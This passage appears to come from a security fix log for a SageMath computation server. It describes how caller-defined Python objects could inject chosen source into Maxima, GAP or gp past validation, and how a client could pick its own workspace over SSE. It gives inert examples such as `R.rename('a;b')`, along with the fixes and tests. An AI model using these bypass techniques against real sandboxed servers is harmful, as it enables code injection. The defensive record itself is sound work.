code made, because such an object chooses its text each time it is asked.
One of Sage's own objects could be made to do the same. Sage's Python-level
objects (algebraic numbers, quotient ring elements, `oo`, permutations,
graphs) keep their attributes in an instance dict, and Sage's methods read
them when they write the object's text: `a = QQbar(2); a._repr_ = ...` or
`a._maxima_init_ = ...` replaced what `str()` and the Maxima conversion
return, so the check could read one text and Maxima receive another, or
none of the checks see the Maxima text at all. The same attributes could be
merged in with `sage_wraps(o)(a)`, and an object of caller code's could be
planted where Sage's methods look: `rename()` stores `str(x)`, which for a
caller's `str` subclass can be another caller-made object, whose own
`__str__` answers when SageMath formats it.

Found 2026-12-19 by the review of #374's follow-up. Verified on real Sage
with inert values: an instance `_repr_` and `_maxima_init_` on `QQbar(2)`
changed `str()` and what Maxima received, and on main every case below was
accepted.

### Why critical

The text reaches Maxima, GAP, PARI or gp as source, past every grammar check
(items 127 and 128 confine what it can do there).

### The fix

- No attribute is set on, deleted from or augmented on an object of one of
  Python's or Sage's classes (`boundary.store`, which every store passes).
  Caller code's own objects take attributes, and so do its own functions,
  known by the filename `compile()` gave their code (`<sagecell>`,
  `<sage_eval>`), which caller code cannot set.
- The namespace's `sage_wraps` decorates only a function or object of caller
  code's own.
- Where an argument's text is judged, one of Sage's objects whose own
  attributes hold an object caller code made, directly or in a plain
  container, is refused, whatever put it there.
- What counts as caller code's: a class it made, by identity (item 130), a
  function it compiled, or a method bound to either. An immutable class
  (built-in, C or Cython, `NoneType` and `function` among them) never is:
  only a class statement or `type()` makes a mutable one. Before, a built-in
  class no module binds by name counted as caller code's.

The last review of #375 found the same root, a value asked about itself,
in three more places, each present before: a check that read a value's
truthiness or `==` (`if precode:`, `algorithm == "gap"`, `dontfactor or []`,
`value not in (True, False)`, `if not check:`) let a caller's object answer
one way for the check and another for Sage, and `kind in (int, bool)` asked
a caller's metaclass `__eq__`; and a `copy` state in its `(dict, slots)`
form set `__class__` after the class was checked, turning a caller's object
into a real Dokchitser with a planted gp program. Those checks now compare
exact types and identities (a flag is `True`, `False`, or 0 or 1 of `int` or
Sage's `Integer`; `pari_precode` is `None` or `''`; an unchecked semidirect
product is anything but `True`), and a copy's class is checked again after
its state is applied. The same question was asked of classes by the
boundary's own caches: its verdicts and its plain iterables were keyed by
the class, so a caller's metaclass equal to everything and hashed as `list`
passed for a plain iterable, iterated without holding what it yields, and
one hashed as a held class could write over that class's verdict. They are
keyed by identity now.

The review of #376 found two things to correct and two more routes, and the
same root in item 125's guards. The identity check read a class's
`__flags__` and `__mro__` by plain attribute lookup, which asks the
metaclass first: a caller's metaclass answering them with properties passed
its class for a built-in one, or left Dokchitser's or `Expression`'s class
out of the MRO the method rules are looked up in. They, and a class's
module, name and namespace, are now read through `type`'s own descriptors,
as the boundary reads them. The store rule refused Sage's documented option
objects (`Partitions.options.display = 'exp'`) and numpy's `a.shape = ...`:
it now refuses only a store that lands in the object's own dict, and leaves
a data descriptor the class defines, and an option name Sage's
`GlobalOptions` validates, to the class. A deep copy refused after its slot
state set `__class__` left what it built in a memo dict the caller owns:
such a state is refused before anything is built, and a later refusal takes
the object out of the memo. A plain list passed whole (`number_of_tuples`'
set, an unchecked semidirect product's generators) was not looked into: the
caller-object check now walks plain containers at any depth. And item 125's
ECL and SymPy guards knew Python's and Sage's numbers and SymPy's `Basic` by
`(module, name)`, so a `str` subclass named `("builtins", "int")` passed
for an integer and was handed to `EclObject`, which hands a string to ECL's
reader; they compare the classes themselves now.

Its review of that found five more routes, each present before. The test
that fails closed for refusals had also granted stores: Sage defines
`function()`'s class inside a function, where no module binds it, so
`f._maxima_init_ = ...` was accepted. What may take attributes (and what
`sage_wraps` decorates) must now be shown to be caller code's: a class whose
module is the caller's namespace, an object of one, or a function it
compiled. A ring's variable names are a Cython slot, a data descriptor
too: only a public one is left to the class. Sage's option setter checks a
value's kind, so a caller's `str` subclass was taken as a display option:
`GlobalOptions.__setitem__`, which the attribute and the call form both
reach, refuses an object caller code made. `Sequence([1, C()])` keeps the
caller's object: Sage's subclasses of list, tuple, set and dict are looked
into too, through the base type. And `copy` takes any tuple as a slot state
and reads its slots with `.items()`: a two-part state passes only as an
exact tuple whose slots are None or an exact dict of plain names.

And its review of that: the slot rule had also refused a pair handed to an
object's own `__setstate__`, which copy never reads as slots (a class whose
`__getstate__` returns a pair stopped copying); it now applies only when the
class has no `__setstate__`, and on either route no dict in a state may name
`__class__` or use anything but a plain name as a key, since an inherited
`__setstate__` may set each key. The worker runs as `python -m`, so its own
classes have `__main__` as their module too, and `attrcall`'s object, which
is the worker's, took `a.name = ...`; `attrcall` now screens its name again
as it reads it. And `function('g', print_func=p)` printed every expression
of `g` through caller code's `p`.

The fix for those was reviewed in turn. Recording each class caller code's
class statements made was the wrong test: a statement's metaclass can hand
back a class already alive, Sage's among them, and a class is not recorded
while its own `__init_subclass__` runs, nor when `type()` makes it, nor when
Sage swaps a caller's `Parent` for a category class derived from it. What
caller code made is now judged by what the class is: a mutable class whose
module is `__main__`, that no module binds (the worker binds its own), that
Sage did not build, and that defines no function of the worker's own module
(the worker's `attrcall` class, made in a function, does; a library function
held as a class attribute, `solver = solve`, is no sign either way); an
object is caller code's if any class in its MRO is. No `print_func` is taken at
all, since one wrapped in a callable of Python's (`staticmethod`) is still
caller code's. And copy's slot rule now applies unless copy certainly hands
the state to the object's own `__setstate__`: a method C made, not a
property that can hide it, with no `__getattribute__` of caller code's to
answer otherwise, its flags read through `type` as everywhere else.

The last review before the merge found that a deep copy applies its own deep
copy of the state, made by the state's `__deepcopy__` after the object is
built: that method could hand back a state the checks never saw, and keep
the object from the memo while its class changed. Fixed after the merge
(#376): the state a deep copy applies is judged as the state given was,
before it is applied. Its review found that caller code still runs between
the check and the use (the reduce function copy calls, a `__getattr__` that
copy's `hasattr(y, '__setstate__')` reaches) and could edit a dict that had
passed, and that a tuple subclass answers `len()` as it likes: copy now
applies a checked copy of the state, given or deep-copied, never an object
caller code still holds, and a tuple subclass is refused unless the object's
own `__setstate__` takes it. A dict of any class is checked and copied as a
dict, read through `dict.items` rather than its own methods, on either path
(the first version of that copy looked only at exact dicts, and let a dict
subclass naming `__class__` through to an own `__setstate__`). For an own
`__setstate__` a dict of Python's or Sage's own class (`defaultdict`,
`Counter`, `OrderedDict`) is copied in that class, its keys checked, so a
copy keeps what made it so; only caller code's dict classes become plain
dicts. And only a function, a `staticmethod` or a C, Cython or pybind11
method counts as an object's own `__setstate__`: on Python 3.12 a
`classmethod` binds through what it wraps, a property of caller code's among
them, which could hide it from copy (follow-ups, 2026-12-19 and 2026-12-20;
pybind11's `instancemethod`, which contourpy and scipy's HiGHS bindings use,
was left out at first, refusing copies of their two-part pickles).

### How to verify

`tests/test_arguments.py` and `tests/test_boundary.py` check each rule with
stand-ins. On real Sage, `test_caller_strings_reach_no_interpreter_as_source`
refuses an instance `_repr_` and `_maxima_init_`, an attribute on an
algebraic real, `sage_wraps` onto an algebraic number, a value renamed
with a caller's string, a falsy-then-truthy `pari_precode`, a caller's
`algorithm`, a flag equal to everything, a class whose metaclass says it is
`int`, a copy whose slot state sets `__class__` (also as a tuple subclass),
a class whose metaclasses fake `__flags__`, a plain list or a `Sequence`
holding a caller's object, `_maxima_init_` on `function('f')`, a ring's
`_names`, a caller's string as an option's value, a renamed `attrcall` and a
caller's `print_func` (also under `staticmethod`) and a class statement whose
metaclass returns Sage's class, each accepted on main (or failing past the
check); three earlier cases are now
refused at the store, before the checks that also stop them. The
counterweights set attributes on caller code's own objects, functions and
classes, set `Partitions` and `Tableaux` options and a numpy array's shape,
rename a Sage object with a plain string, decorate with `sage_wraps`, and
check that a refused deep copy leaves nothing built in its memo, nor in what
a state's `__deepcopy__` kept, and that an
object whose `__setstate__` takes a pair still copies; classes of caller
code's take attributes in `__init_subclass__`, when `type()` made them, and
as a `Parent` whose class Sage swapped.

### Status

Fixed 2026-12-19; the last review's deep-copy finding fixed in a follow-up 2026-12-19.

## 132. An object of caller code's could choose the source Sage writes into GAP and Maxima — high — DONE

### What was wrong

Sage writes an object into another interpreter's source by asking it: an
interface's converter asks its `_<name>_` and `_interface_init_` methods
(and only then falls back to `str()`), libgap asks `_libgap_` and
`_gap_init_`, and Sage's own code calls `_<name>_init_` directly. Caller code
could define those methods on its own classes, or inherit them from Sage's
classes (a subclass of a ring inherits a `_gap_init_` that writes its
`_repr_`), and then hand Sage such an object where it wanted one of its own:
`GL(2, R)` formats `R._gap_init_()` into the GAP command it runs (`SL` and
`Sp` likewise), and `assume(x, 'integer')` writes `x._maxima_init_()` into
Maxima's `declare`. And a name `rename()` gave one of Sage's objects reached
the source as it was, for an object whose interpreter text is its printed
form.

Found 2026-12-20 while listing what stayed open before 0.16.0, by a sweep of
36 Sage functions with an object whose hooks only recorded that they were
asked: `GL` (and `groups.matrix.GL`) asked `_gap_init_`, `assume` asked
`_maxima_init_`; the rest converted the object through Sage's own code or
refused it. Shown on main with inert text: each case reached Sage past the
boundary, and `R.rename('a;b')` and setting a hook were accepted.

### Why high

The text is GAP's or Maxima's source. Items 127 and 128 confine what it can
do there (no programs, no file writes, no files outside the interpreters'
own), so this is not critical; it is still the interpreter running what
caller code chose.

### The fix

- Every class caller code makes refuses every interface hook (the
  `_<interface>_` and `_<interface>_init_` methods of the 26 interfaces Sage
  has, `_interface_init_`, `__pari__`, `_sympy_`), over what it defines or
  inherits, and its own `__getattribute__` cannot hand one out: set as its
  class statements make it (the worker's `__build_class__`) or as `type()`
  hands it back (the boundary's `hold`). A refusing hook raises the
  refusal, so Sage's converters never reach their `str()` fallback.
- No interface hook is set on any object, caller code's own included, or
  arrives in a copy's state.
- The two sites where Sage asks an argument for its hook refuse an object of
  caller code's as it arrives: the ring `GL`, `SL`, `Sp`, `GO` and `GU` take
  (`normalize_args_vectorspace`, in each module that binds it) and an
  assumption's variable (`GenericDeclaration`).
- A name `rename()` gives holds none of `; $ " ' \ # ? `` ` `` or a line
  break, which end a statement, open a string or a comment, or reach Lisp in
  those interpreters.

### How to verify

`tests/test_arguments.py`, `tests/test_boundary.py` and
`tests/test_sage_worker.py` check each rule with stand-ins. On real Sage,
`test_caller_strings_reach_no_interpreter_as_source` refuses `GL(2, H())`,
`assume(H(), 'integer')`, a hook on a class defined here, setting one, and
`R.rename('a;b')`, each accepted on main; the counterweights build `GL(2, 3)`
and `GL(2, GF(4))`, assume an integer and forget it, rename a ring `Ring A`,
and print an object of a class defined here.

### Review of #381

The review found four ways past the first version, each shown on real Sage
with inert text before the fix and refused after:

- **A class could carry the mark.** The refusal left a mark in the class's
  own dict and skipped a class already holding it, which a class body or a
  `type()` dict could. It is now a registry of the classes judged, by id and
  compared by identity, which caller code cannot write.
- **A `__module__` other than `__main__` spared a class.** The refusal took
  only classes whose module is caller code's namespace, and three-argument
  `type()` takes `__module__` from its dict (a metaclass can do the same in
  a class statement). Now a class is spared only when every class in its MRO
  is certainly Python's or Sage's: immutable, bound by its module where it
  says, built by Sage's `dynamic_class`, alive before caller code ran (an
  mpmath context makes its `mpf` with `type()`; recorded at install), or
  holding nothing but functions compiled under its own qualified name from a
  file caller code cannot name. The last is how a class a Sage function
  defines when called is recognised (`function()`'s `NewSymbolicFunction`,
  with the evaluation callbacks `function()` attaches); a class holding a
  data entry, a callable of another kind or another class's function is not.
  A metaclass is left alone (it decides lookups on classes, not on the
  objects Sage asks), and a class whose metaclass keeps a hook from being
  replaced is refused.
- **A class made inside a builtin never passed `hold`.** `map(type, ...)`
  makes the class in C, and unpacking it is not guarded. Now a class is
  judged when the boundary first classifies an object of it, and when a
  container holding it is held; a base's `__getattribute__`, not only the
  class's own, is kept from handing out a hook; and the refused hooks are
  data descriptors, which no entry in an object's own dict stands in for.
- **`rename()` checked one text and Sage stored another.** The rule read
  the name's text, then Sage read it again; an object whose text changes (a
  `Word` of letters defined here, whose `_data` no check reads) gave `x` to
  the check and `a;b` to Sage. Sage is now given the exact text checked, as
  a plain string.

The integration test refuses each of the four routes and checks that the
stored name is the text checked; `function()` with an evaluation callback
still integrates, and solving an ODE through Maxima, `GL(2, 3)`, assumptions
and printing work as before.

The next review found three more. The `__getattribute__` wrapper went on a
class whose `__getattribute__` was Python's or Sage's (`dict`'s,
`Element`'s), and copy then counted it as caller code's and dropped the
class's own `__setstate__`: only a `__getattribute__` of a class not
certainly Python's or Sage's is wrapped now, and copy judges whose
`__getattribute__` answers in the same fail-closed way. `GL(2, super(H, h))`
handed Sage a proxy that looks hooks up past the class's refused ones: the
argument check now judges the object behind a `super()` proxy, read through
`super`'s own descriptors, which a subclass cannot answer for. And `rename()`
names could open a comment (`/*` in Maxima, gp and Singular, `//` in
Singular): a name now holds letters, digits, spaces and the signs a
mathematical name uses (`. , ( ) [ ] { } + - * / < > = |`, the caret), and
no comment's opener or end.

The review of the merged branch found that a reset spared what caller code
had made: the namespace is built again on a reset, which recorded the
unbound classes alive then, caller code's among them (the boundary's
verdicts keep them), as pre-existing. They are recorded once now, before
caller code first runs, and never from caller code's namespace. It also
found the two guarded sites took any object of Sage's: `assume(Word('x'),
'integer')` wrote the word's letters into Maxima's `declare` (shown on real
Sage), and a graph's name would reach GAP's `GL` command. An assumption's
variable must now be a symbolic expression and a matrix group's ring one of
Sage's rings. And the expression converter asks an operator for
`_<name>_init_evaled_` before `_<name>_init_`: that family, and the
`python` interface's hooks, are refused with the rest.

Its last review noted two more: a metaclass's `mro()` could put another
class ahead of the class itself, whose hooks lookup then found, so a class
not first in its own MRO is refused; and the feature an assumption names,
the other value Maxima's `declare` is given, could be a `str` subclass that
passes Sage's check by its `__eq__` and chooses its text by its `__str__`,
so it must be a plain string.

### Status

Fixed 2026-12-20; the review of #381 fixed 2026-12-20; its next three reviews fixed 2026-12-20.

## 133. A value's text could change between the check and Sage's reading of it — high — DONE

### What was wrong

Where Sage pastes an argument's text into another interpreter's source, the
checks of items 129 to 132 read that text once (`check_text` and its kin)
and judge it, then hand Sage the value, which reads it again. An object of a
class caller code defines can answer differently each time, so such objects
are refused before their text is read: by themselves, in lists, tuples,
sets and dicts, and in a Sage object's own attributes. Not where else a
Sage object keeps what it is given: a word's letters sit in its C-level
`_data`, an `ElementWrapper`'s value in a C field, a numpy object array's
items where the collector does not look, and `SR(f)` keeps a `float`
subclass as the Python object a numeric expression wraps. Their text is
their items' text, read afresh each time.

Shown on main with inert text, an object whose text is `1` when first read
and `5` after: `desolve_rk4(diff(y, x) - y, y, ics=[0, Word([H()])], ...)`
passed the check as `1` and Maxima's `rk` command got `5` (the result was
5*e^0.2); likewise in an `ElementWrapper`, a numpy object array and
`SR(F(1.0))`. Found 2026-12-20 following a review of #381, which noted the
read-twice pattern when `rename()` was fixed to hand Sage the text it
checked.

### Why high

What Sage pastes is Maxima's, GAP's or gp's source, as in item 129; items
127 and 128 confine what that source can do there, so not critical.

### The fix

A check now looks through everything an argument holds, before reading its
text (`_held_inside` in `arguments.py`): what the garbage collector sees
(slots, C fields, items, dicts), a weak reference's referent, a numpy
object array's items, and a symbolic expression's operands and the object a
numeric one wraps. It does not look into modules, classes, functions or
code (those are judged themselves, and lead into all of Sage's namespaces),
nor a parent or category an element points to, which is not part of the
element's text; a parent passed as the argument itself is looked into. It
looks at no more than 200,000 objects and refuses past that.

### How to verify

`tests/test_arguments.py` checks each place with stand-ins (a slotted
object, a weak reference, a numpy array, a wrapping expression, a parent),
what is left alone, and the limit. On real Sage,
`test_caller_strings_reach_no_interpreter_as_source` refuses the four
`desolve_rk4` cases and a `rename()` of a word of such letters, and the
counterweights run `desolve_rk4` with a Sage rational and an expression and
build a permutation group of 2,000 generators (checked in 0.03 s).

### Review of #383

Its review noted four things, each fixed. Two would have refused what is
fine: a ring is looked into, and Sage's coercion and caching bookkeeping
(`MonoDict`, `TripleDict`, maps, actions, cached methods' results) keeps
what was asked of the ring, caller code's classes among it; that
bookkeeping is no part of a ring's text and is not looked into (the case
was not shown on real Sage: `GL(2, QQ)` still built after lookups,
conversions and actions with classes defined here). And the limit counted
numbers, so a coefficient list of more than 200,000 was refused; numbers and
strings hold nothing and are no longer counted. Two let a changing text
through: the walk remembered only ids, and a symbolic expression's operands
are made afresh, so a freed one's id passed for a later one's; every object
looked at now stays alive until the walk ends. And functions were not
looked into at all: a Sage function's closure and defaults, and the object a
builtin or Cython method is bound to, now are (never its globals, a
module's namespace).

The next review found three more places a changing text could hide. A
parent was not looked into, but an element can print through it (a
`CombinatorialFreeModule` element through its parent's print options, which
`print_options(prefix=...)` sets): parents are looked into now, all but the
coercion bookkeeping and categories. A structured numpy array's records are
`numpy.void`, whose object fields the collector does not see (on main such
a record's text reached Maxima): an array holding objects is read as Python
objects. And a cached function's wrapped function was hidden with its
cache: what a cached function or method wraps and is bound to is looked
into, its cache of earlier answers still not.

Its last review, after the merge, noted three more, closed in a follow-up: a
record of a structured array on its own (`a[0]`, a `numpy.void`; on main its
text reached Maxima) is read as Python objects too; the answers a cached
function keeps are looked into, since its public `set_cache` sets them (the
arguments they were asked for still not, which hold caller code's objects
where it asked a parent about them); and a symbolic expression's function
is looked into unless it is certainly Sage's or Python's (`sin`, or the
class `function()` defines when called), as the interface-hook refusal
judges classes.

The review of that follow-up (#387) found it had made `GL` refuse a ring
whose large listing Sage had cached: after `GF(300007).list()`, `GL(2,
GF(300007))` held "more than 200000 objects to look through" (shown on real
Sage). Only an object that leads somewhere new counts toward the limit now,
so an element whose only content is its parent, already seen, does not;
`GL` over that field builds again. It also noted that a cached method of no
arguments keeps a single answer, a dict among them, whose keys went
unchecked (it is looked into whole now), and that `diff(F(x), x)`'s
operator holds `F`, which is judged as the function now.

### Status

Fixed 2026-12-20; the review of #383 fixed 2026-12-20; its next review fixed 2026-12-20; its last review's notes followed up 2026-12-20; the review of #387 fixed 2026-12-20.

## 134. A `.sage()` read off a computed value was refused as reaching into the `sage` module — low — DONE

### What was wrong

`a = QQ(1); a.sage()` was accepted and `QQ(1).sage()` was refused, with
"Reaching into the 'sage' module is not permitted; name the function
directly: 'sage'". The module rule reads a chain's first segment as its
root, and `attribute_segments` leaves out a root that is not a Name, so in
`<call>.sage`, `<subscript>.sage` or `(a + b).sage` the method `.sage` was
read as the `sage` module. Interface objects convert back with `.sage()`,
so SageMath's own doctests write it often: the 2026-12-30 sweep on 11.0
counted 139 refusals of exactly this shape, every one a single segment.

Found 2026-12-30 by the refusal analysis
(`scripts/analyse_module_reach.py` recovered no `sage`-rooted chain for
them; the leaf the message named was `sage` itself).

### Why low

Nothing was reachable that should not be: the refusal was a false positive,
and the bound form, accepted all along, reads the same attribute off the
same value. What it cost was the message. Of the 139, 101 call `.sage()` on
an external program's object (Macaulay2, libgap, FriCAS, R, Magma, gp, ...)
and were told to name a function that does not exist, instead of why they
were refused.

### The fix

A chain of one segment is an attribute read off a computed value, and the
module rule now leaves it to the rules that judge such reads
(`_refuse_forbidden_attribute_chain`, `read_off_a_value`). Only that
shape: `QQ(1).sage.misc` still fails on its own two-segment node, and every
case of item 89's list (`things[0].sage.rings.ideal.Katsura` among them)
stays refused. At runtime the value is judged as it always was: on real
Sage `G.gap().sage()` is refused by the boundary ("Attribute 'sage' of
`G.gap()` is not offered. A GAP object evaluates GAP code ..."), exactly as
`v = G.gap(); v.sage()` is.

### How to verify

`tests/test_security_bypass.py` accepts four one-line spellings, checks the
bound form beside them, refuses the longer chains and the bare `sage`, and
checks that `gp('2 + 2').sage()` is refused for `gp`, not for the module.
On real Sage, `test_a_sage_method_on_a_computed_value_runs_as_the_bound_form_does`
asserts the one-line and bound spellings end the same way, for a rational
and for two GAP objects.

### Corpus

On SageMath 11.0's doctests, 2026-12-30: 379,190 -> 379,225 accepted
(98.8813% -> 98.8904%), 4,290 -> 4,255 refused. The "name the function
directly" rule went from 215 to 76, the external-program rule from 1,962
to 2,063 (ceiling 0.6%, now 0.538%) and the forbidden-access rule from 89 to
92. The verdict fingerprint moves (96578a5a...), on purpose: 139 verdicts or
messages changed. The 35 now accepted pass the validator; like every
accepted example, an interface object among them is still refused by the
runtime boundary when it runs.

On the passagemath runtime (10.8.17, its CI lane): 363,454 -> 363,475
accepted (98.9726% -> 98.9783%), 3,773 -> 3,752 refused; fingerprint
934678a3....

### Status

Fixed 2026-12-30.

## 135. Thirty-two Python `math` names were offered that Sage does not bind — low — DONE

### What was wrong

`log10(100)`, `comb(5, 2)` and `fma(2, 3, 4)` passed validation and then
failed with "name 'log10' is not defined". `scripts/generate_allowlist.py`
added every name in `vars(math)` to the allowlist, so that the pure-Python
test worker, which runs `from math import *`, could use them. On SageMath
11.0, 32 of them have no binding in Sage's namespace: `cbrt`, `comb`,
`copysign`, `degrees`, `dist`, `exp2`, `expm1`, `fabs`, `fma`, `fmod`,
`frexp`, `fsum`, `hypot`, `inf`, `isclose`, `isfinite`, `isinf`, `isnan`,
`ldexp`, `lgamma`, `log10`, `log1p`, `modf`, `nan`, `nextafter`, `perm`,
`radians`, `remainder`, `sumprod`, `tau`, `trunc`, `ulp`. The passagemath
list, generated on Python 3.12, had 31 (no `fma`).

Two things made it worse than a late NameError:

- `from math import log10` was dropped before validation, as an import
  that names only offered names, so the caller still got the NameError.
- `tau` is a Greek letter, but an offered name is never declared as a
  symbol, so `tau + 1` failed while `omega + 1` worked. The tools already
  declared it, because `declare_free_symbols` asks whether Sage binds the
  name; only `evaluate_sage` failed.

The drift test that compares the allowlist with the installed Sage added
`vars(math)` to its side of the comparison as well, so its removals check
never saw these names.

First seen 2026-09-15, when a spelling hint keyed on `comb` never fired
because validation accepted the name. The cause was found 2026-12-31, when
the refusal analysis showed `fma` as offered but raising NameError on Sage.

### Why low

Nothing became reachable: every name was a pure function or constant in
Python's `math`, and a name Sage does not bind can't be read. The cost was
wrong answers to callers. They were told a name was offered, then that it
did not exist, and were given no Sage spelling. And `tau` could not be used
as a symbol in `evaluate_sage`.

### The fix

- The generator adds nothing that Sage does not bind. Both allowlists were
  regenerated; the diff removes exactly the 32 names (31 on passagemath)
  and adds none.
- The drift test compares the allowlist with Sage's namespace and the
  restricted builtins only, so an allowlisted name Sage does not bind now
  fails it.
- Twenty-one of the names get a Sage spelling in `_SAGE_SPELLINGS`, such as
  `log10` → `log(x, 10)`, `comb` → `binomial(n, k)`, `inf` → `oo` and
  `isnan` → `RR(x).is_NaN()`.
- A refused `from <module> import ...` now names the spelling of each
  imported name that has one: "SageMath spells 'log10' as log(x, 10)".
- `tau` is declared as a symbol like the other Greek letters, and it is no
  longer in the tool prelude's `_excluded` set (the generated-code
  snapshot changes on that one line, at its 8 sites).

### How to verify

`tests/test_sage_worker.py` checks, for both allowlists, that none of the
32 names is offered, and that `tau` is auto-declared beside `omega`.
`tests/test_security.py` checks that `from math import sqrt, comb, inf`
names the spellings of `comb` and `inf` and not of `sqrt`. On real Sage:

- `test_math_names_sage_does_not_bind_are_refused_with_its_spelling`
  evaluates `tau + 1`, then checks that `log10`, `comb`, `fma`, `inf` and
  `from math import log10` are refused with their spelling and that
  `log(1000, 10)` is 3;
- `test_every_sage_spelling_hint_computes` runs every new spelling;
- `test_the_caller_allowlist_matches_this_sage` now compares without
  `vars(math)`.

### Corpus

Unchanged on SageMath 11.0's doctests, 2026-12-31: the verdict fingerprint
is still 96578a5a.... Sage's own examples never read these names (Sage does
not bind them), so the fix changes no doctest's verdict or message.

### Status

Fixed 2026-12-31.

## 136. On SSE a client chose its own workspace scope with a request header — low — DONE

### What was wrong

On the handshake protocol era, `runtime.client_scope` used `ctx.session_id`
as the caller's workspace scope. That is the transport's session only where
the transport negotiated one: streamable HTTP issues the id and answers an id
it did not issue with 404. Where nothing is negotiated -- the `sse` transport,
and streamable HTTP with `FASTMCP_STATELESS_HTTP` -- fastmcp 4 reports the
request's own `mcp-session-id` header instead (`fastmcp/server/context.py`),
and the client sets that header to anything it likes. So over SSE:

- two clients sending the same header shared one workspace, and a client that
  knew another client's scope could read and change its variables;
- a client sending `__readiness_probe__` worked in the readiness probe's
  workspace, which every server has under that fixed key. A long computation
  there makes `/ready` time out, so an orchestrator stops routing to the pod
  or restarts it. With persistence on, what the client ran there was
  journalled under that key, which, unlike any client's key, is the same in
  the next process, so the next start replayed it at its first `/ready`.

`SageSessionManager.key_for` refused only scopes containing `::`, so nothing
kept a client key off the probe's.

### Why low

The default transport is streamable HTTP, which negotiates its session ids,
and stdio has one client per process; neither was affected, nor was the
2026-07-28 era, where fastmcp ignores the header and a call by name is refused.
Reading another client's workspace needs its scope, a random id the server
never sends to anyone else (items 57 and 58). The probe's workspace holds only
`1 + 1`, and what a client planted there was validated like any caller code,
both when it ran and when it was replayed. What a client gained was the
ability to stall the readiness probe, and to make that last across restarts
when persistence is on. It is item 99's shape on another path: a scope taken
from a header nothing validates.

### The fix

- `runtime.transport_scope` gives a handshake-era call the scope the
  transport negotiated, read off the MCP SDK's per-client `Connection` the
  way fastmcp reads it. Where there is none, the connection gets a scope the
  server makes (`conn-<128 random bits>`), kept in the connection's own
  state, so it lasts exactly as long as the connection. Nothing the client
  sends picks it.
- `key_for` also refuses a scope starting with `__`
  (`manager.RESERVED_SCOPE_PREFIX`), the readiness probe's prefix, so no
  client key can reach a workspace the server keeps for itself whatever a
  scope turns out to be.

### How to verify

Written first, and failing against the code before the fix:

- `tests/test_session_identity.py::test_sse_clients_sending_the_same_session_id_do_not_share_a_workspace`
  starts the real server on SSE and connects two clients that send the same
  `mcp-session-id` value. The first binds a variable; the second must get
  a NameError for it. Before the fix it read the value. This goes through
  the real SDK and fastmcp, so it also fails if the connection stops
  resolving where `transport_scope` reads it.
- `test_a_session_id_the_client_sent_is_not_its_scope` and
  `test_the_session_id_the_transport_negotiated_is_the_scope` pin both
  cases on the shapes fastmcp hands a tool.
- `test_no_client_scope_reaches_the_servers_own_workspaces` checks that the
  readiness key carries the reserved prefix and that `key_for` refuses it,
  with and without a workspace name.

The integration suite ran in the SageMath 11.0 container.

### Status

Fixed 2026-12-31, found by a code review of #421.

## 137. An import of offered names bound SageMath's object where the module's meant something else — low — DONE

### What was wrong

`rewrite_permitted_imports` drops `from X import a, b` when every name is
already offered, on the argument that nothing is imported, so nothing new
becomes reachable. That argument holds. But the caller then gets SageMath's
object under the name, and for some names SageMath's object is a different
function. On SageMath 11.0, through a real worker:

- `from itertools import product; list(product([1, 2], [3, 4]))` answered
  `[3, 4, 3, 4]`. SageMath's `product` is the symbolic product.
- `from operator import mod; mod(7, 3) + 5` answered 0, not 6: SageMath's
  `mod` is a residue class in Z/3Z. The same for `numpy.mod` and
  `gmpy2.mod`.
- `from numpy import std; std([1, 2, 3, 4])` answered `sqrt(5/3)`, the
  sample deviation. NumPy's default divides by n and gives 1.118.
- `from random import seed; seed(1)` returned a generator state and seeded
  nothing.
- `from numpy.random import beta; beta(2, 3)` answered 1/12, the Beta
  function, not a draw.
- `statistics.mode` returned a list; `numpy.histogram` a plot.
- Others failed with errors that point away from the import: `log2(8)` from
  `math`, `numpy`, `gmpy2` or `mpmath` (SageMath's `log2` is the constant
  log 2), `operator.add`/`mul`, `numpy.var`/`diff`/`random`,
  `scipy.integrate`/`stats`, `mpmath.diff`/`limit`/`taylor`/`norm` and
  `numpy.linalg.solve`.

The advice for a refused `itertools` import named SageMath's `product` as
the alternative, the same wrong function.

Found 2027-01-01 by the refusal pass, in the import lines the corpus sweep
excludes.

### Why low

Nothing became reachable: the caller got an object the namespace already
offered. The cost was wrong answers, some of them silent, which is worse
for a mathematics server than a refusal.

### The fix

- `refusals._FALSE_FRIENDS` lists 28 (module, name) pairs whose SageMath
  object answers the module's usual call differently, each with what the
  name is in SageMath and a spelling that works.
  `refusals._FALSE_FRIEND_MODULES` covers every name from `numpy.random`
  and `scipy.stats`, whose names are samplers and distributions there and
  often special functions here.
- The rewrite keeps such an import instead of dropping it. The validator
  then refuses it, saying it is refused rather than dropped and why:
  "SageMath's product is the symbolic product, not the Cartesian one: use
  cartesian_product([A, B]) or [(a, b) for a in A for b in B]". Keeping an
  import can only refuse more, so the rewrite's safety argument is
  unchanged.
- Names SageMath computes the same way, exactly where the module would
  round, are still dropped by design: `math.sqrt`, `statistics.mean`,
  `scipy.special.gamma`.
- The `itertools` advice names `cartesian_product`, `Permutations` and
  `Combinations`; `operator` gets advice of its own.

### How to verify

Written first, and failing against the code before the fix:

- `tests/test_security_bypass.py::test_an_import_whose_name_means_something_else_in_sage_is_refused`
  checks every entry, plain and aliased: the rewrite keeps the import and
  the refusal carries the entry's words. Companion tests cover the two
  sampling modules, a false friend beside a name with a spelling
  (`from math import log2, log10`), and that every entry's name is offered
  on both allowlists.
- `test_an_import_that_changes_nothing_is_dropped` no longer lists
  `from itertools import product` as a no-op.

On real Sage, `test_every_false_friend_import_is_refused_and_its_spelling_computes`
checks that each entry's module object is not the namespace's, that the
worker refuses each import with the entry's words, and that every
recommended spelling computes.

### Corpus

Unchanged: the sweep excludes every example holding an import, so no
verdict or message it counts can move.

### Status

Fixed 2027-01-01.

## 138. A vetted import bound SageMath's object past the worker's guards on `factor` and `sage_wraps` — high — DONE

### What was wrong

The worker replaces some names in the namespace with guards of its own: the
functions item 129 guards (`factor`, `taylor`, the `desolve` family and the
tuple counters), `sage_wraps` (item 124) and the caller shims `attrcall` and
`set_verbose`. A vetted star-export module that re-exports one of these
names holds Sage's unguarded object under it. On both runtimes,
`sage.modular.dims` and `sage.rings.qqbar` list `factor`, and
`sage.structure.element` lists `sage_wraps`.

A module's list authorizes three spellings, and only one of them left the
guarded names out:

- `from <module> import *` was expanded without item 129's names, but
  with `sage_wraps`.
- `from sage.modular.dims import factor, CO_delta` was permitted, since
  every name is on the module's list, and bound the module's `factor`. On
  its own, `from sage.modular.dims import factor` was dropped as an import
  of an offered name, so only a form with a second, unoffered name reached
  the module.
- The dotted `sage.modular.dims.factor` was permitted as the long
  spelling of a star export.

